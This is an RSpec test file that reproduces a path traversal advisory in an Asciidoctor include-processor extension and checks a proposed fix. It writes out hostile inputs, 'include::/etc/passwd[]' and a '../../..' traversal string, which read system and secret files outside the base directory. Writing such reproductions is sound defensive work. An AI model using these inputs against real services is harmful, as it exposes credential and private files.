# frozen_string_literal: true
#
# RSpec reproduction for GHSA-v222-6mr4-qj29
# Path Traversal via nil jail in resolve_target_path
#
# Run: bundle exec rspec spec/path_traversal_spec.rb

require_relative 'spec_helper'
require 'asciidoctor/include_ext/include_processor'
require 'tmpdir'

describe 'GHSA-v222-6mr4-qj29: Path Traversal' do
  let(:processor) { Asciidoctor::IncludeExt::IncludeProcessor.new }
  let(:base_dir) { Dir.mktmpdir('asciidoc_jail') }

  after { FileUtils.rm_rf(base_dir) }

  before do
    processor.define_singleton_method(:freeze) { self }
  end

  context 'in UNSAFE mode (default for CLI)' do
    let(:options) do
      processor_ = processor
      {
        safe: :unsafe,
        header_footer: false,
        base_dir: base_dir,
        extensions: proc { include_processor processor_ },
      }
    end

    it 'allows reading /etc/passwd via absolute path (vulnerability)' do
      output = Asciidoctor.convert("include::/etc/passwd[]", **options)

      # This SHOULD be blocked but is not due to nil jail
      expect(output).to include('root:')
    end

    it 'allows reading files outside base_dir via relative traversal (vulnerability)' do
      secret_dir = Dir.mktmpdir('asciidoc_secret')
      secret_file = File.join(secret_dir, 'secret.txt')
      File.write(secret_file, 'PATH_TRAVERSAL_PROOF')

      traversal = "../../../../../../../../..#{secret_file}"
      output = Asciidoctor.convert("include::#{traversal}[]", **options)

      expect(output).to include('PATH_TRAVERSAL_PROOF')

      FileUtils.rm_rf(secret_dir)
    end
  end

  context 'with the fix (base_dir passed as jail)' do
    it 'blocks absolute path traversal' do
      # Demonstrate what the fix would look like
      fixed_processor = Asciidoctor::IncludeExt::IncludeProcessor.new
      fixed_processor.define_singleton_method(:freeze) { self }
      fixed_processor.define_singleton_method(:resolve_target_path) do |target, reader|
        return target if send(:target_http?, target)
        path = reader.document.normalize_system_path(
          target, reader.dir, reader.document.base_dir,
          target_name: 'include file'
        )
        path if ::File.file?(path)
      end

      expect(fixed_processor).to receive(:process).at_least(:once).and_call_original

      fixed_proc = fixed_processor
      output = Asciidoctor.convert(
        "include::/etc/passwd[]",
        safe: :unsafe,
        header_footer: false,
        base_dir: base_dir,
        extensions: proc { include_processor fixed_proc }
      )

      expect(output).not_to include('root:')
    end
  end
end
